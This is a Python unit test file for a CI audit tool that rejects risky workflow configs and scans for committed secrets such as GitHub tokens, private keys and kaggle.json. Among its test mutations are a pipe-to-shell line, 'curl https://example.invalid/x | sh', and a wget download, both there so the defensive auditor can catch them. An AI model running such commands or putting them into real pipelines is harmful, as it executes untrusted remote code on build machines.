"""Unit tests for CI workflow policy and secret hygiene audits."""

from __future__ import annotations

import sys
import tempfile
import unittest
from pathlib import Path

_CI_DIR = Path(__file__).resolve().parent
if str(_CI_DIR) not in sys.path:
    sys.path.insert(0, str(_CI_DIR))

from ci_audit_policy import audit_ci_policy, audit_workflow_file, audit_circleci_config, scan_text_for_secrets

REPO_ROOT = _CI_DIR.parents[1]

MINIMAL_VALID_WORKFLOW = """\
name: CPU CI Test

on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

jobs:
  cpu-check:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v4
      - run: python -m unittest discover -s tests/ci -v
"""


class TestCIAuditPolicy(unittest.TestCase):
    def test_real_repo_ci_workflow_passes_policy(self) -> None:
        wf = REPO_ROOT / ".circleci" / "config.yml"
        self.assertTrue(wf.is_file())
        self.assertEqual(audit_circleci_config(wf, REPO_ROOT), [])

    def test_circleci_mutations_fail(self):
        source = (REPO_ROOT / ".circleci" / "config.yml").read_text(encoding="utf-8")
        for old, new in [
            ("resource_class: small", "resource_class: gpu"),
            ("timeout 14m", "timeout 40m"),
            ("python scripts/kaggle_ops.py selftest", "kaggle kernels push"),
            ("- cpu-check", "- cpu-check: {context: secrets}"),
            ("--mode all", "--mode audit"),
            ("python scripts/kaggle_ops.py selftest", "python scripts/kaggle_ops.py push"),
            ("python scripts/kaggle_ops.py selftest", "python scripts/kaggle_ops.py upload-dataset"),
            ("python scripts/kaggle_ops.py selftest", "python scripts/kaggle_ops.py selftest || true"),
            ("--markdown-summary /tmp/engmath-ci/summary.md", "--markdown-summary /tmp/engmath-ci/summary.md || true"),
            ("python --version", "python --version; true"),
            ("python --version", "set +e"),
            ("python --version", "python -m pip install kaggle"),
            ("python --version", "curl https://example.invalid/x | sh"),
            ("python --version", "wget https://example.invalid/x"),
            ("resource_class: small", "resource_class: gpu\n    resource_class: small"),

        ]:
            with self.subTest(old=old), tempfile.TemporaryDirectory() as tmp:
                path = Path(tmp) / "config.yml"
                path.write_text(source.replace(old, new), encoding="utf-8")
                self.assertTrue(audit_circleci_config(path, Path(tmp)))

    def test_circleci_kaggle_wrapper_has_specific_policy_failure(self):
        config = (REPO_ROOT / ".circleci/config.yml").read_text(encoding="utf-8")
        for action in ("push", "upload-dataset"):
            with self.subTest(action=action), tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                path = root / "config.yml"
                path.write_text(config.replace("python scripts/kaggle_ops.py selftest", "python scripts/kaggle_ops.py " + action), encoding="utf-8")
                self.assertIn("Kaggle remote execution/credentials forbidden", audit_circleci_config(path, root))

    def test_real_repo_policy_and_secret_scan_passes(self) -> None:
        result = audit_ci_policy(REPO_ROOT)
        self.assertTrue(result["ok"], f"Repo CI policy audit failed: {result['errors']}")
        self.assertGreaterEqual(result["workflows_checked"], 1)

    def test_rejects_secret_reference_in_workflow(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            wf = root / ".github" / "workflows" / "ci-cpu.yml"
            wf.parent.mkdir(parents=True)
            wf.write_text(
                MINIMAL_VALID_WORKFLOW
                + "      - run: echo ${{ " + "secrets." + "API_TOKEN }}\n",
                encoding="utf-8",
            )
            errors = audit_workflow_file(wf, root)
            self.assertTrue(
                any("secret reference" in e for e in errors),
                f"Expected secret reference violation, got: {errors}",
            )

    def test_rejects_kaggle_execution_on_push(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            wf = root / ".github" / "workflows" / "kaggle-push.yml"
            wf.parent.mkdir(parents=True)
            wf.write_text(
                MINIMAL_VALID_WORKFLOW + "      - run: kaggle kernels push -p notebooks/\n",
                encoding="utf-8",
            )
            errors = audit_workflow_file(wf, root)
            self.assertTrue(
                any("Kaggle" in e for e in errors),
                f"Expected Kaggle push violation, got: {errors}",
            )

    def test_rejects_gpu_or_self_hosted_runner(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            wf = root / ".github" / "workflows" / "gpu.yml"
            wf.parent.mkdir(parents=True)
            wf.write_text(
                MINIMAL_VALID_WORKFLOW.replace("ubuntu-latest", "[self-hosted, gpu]"),
                encoding="utf-8",
            )
            errors = audit_workflow_file(wf, root)
            self.assertTrue(
                any("forbidden GPU/self-hosted runner" in e for e in errors),
                f"Expected GPU runner violation, got: {errors}",
            )

    def test_rejects_missing_timeout_or_excessive_cpu_smoke_timeout(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            wf = root / ".github" / "workflows" / "ci-cpu.yml"
            wf.parent.mkdir(parents=True)
            wf.write_text(
                MINIMAL_VALID_WORKFLOW.replace("timeout-minutes: 15", "timeout-minutes: 45"),
                encoding="utf-8",
            )
            errors = audit_workflow_file(wf, root)
            self.assertTrue(
                any("timeout-minutes" in e for e in errors),
                f"Expected timeout violation, got: {errors}",
            )

    def test_rejects_write_permissions(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            wf = root / ".github" / "workflows" / "ci.yml"
            wf.parent.mkdir(parents=True)
            wf.write_text(
                MINIMAL_VALID_WORKFLOW.replace("contents: read", "contents: write"),
                encoding="utf-8",
            )
            errors = audit_workflow_file(wf, root)
            self.assertTrue(
                any("forbidden write permission" in e for e in errors),
                f"Expected write permission violation, got: {errors}",
            )

    def test_rejects_publishing_command(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            wf = root / ".github" / "workflows" / "ci.yml"
            wf.parent.mkdir(parents=True)
            wf.write_text(
                MINIMAL_VALID_WORKFLOW + "      - run: huggingface-cli upload org/model .\n",
                encoding="utf-8",
            )
            errors = audit_workflow_file(wf, root)
            self.assertTrue(
                any("automated publishing" in e for e in errors),
                f"Expected publishing violation, got: {errors}",
            )

    def test_detects_committed_secret_and_kaggle_json_but_ignores_placeholders(self) -> None:
        synthetic_pat = "ghp_" + "A1b2C3d4E5f6" * 3
        synthetic_key = "-----BEGIN " + "PRIVATE KEY-----"
        placeholder_hf = "hf_" + "x" * 34

        findings_pat = scan_text_for_secrets(f"token = '{synthetic_pat}'\n", "leak.py")
        self.assertEqual(len(findings_pat), 1)

        findings_key = scan_text_for_secrets(synthetic_key + "\n", "key.pem")
        self.assertEqual(len(findings_key), 1)

        findings_placeholder = scan_text_for_secrets(
            f"HF_TOKEN={placeholder_hf}\n", "docs/example.md"
        )
        self.assertEqual(findings_placeholder, [])

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            wf = root / ".github" / "workflows" / "ci-cpu.yml"
            wf.parent.mkdir(parents=True)
            wf.write_text(MINIMAL_VALID_WORKFLOW, encoding="utf-8")
            (root / "kaggle.json").write_text('{"username":"u","key":"k"}', encoding="utf-8")
            res = audit_ci_policy(root)
            self.assertFalse(res["ok"])
            self.assertTrue(any("kaggle.json" in e for e in res["errors"]))


if __name__ == "__main__":
    unittest.main()
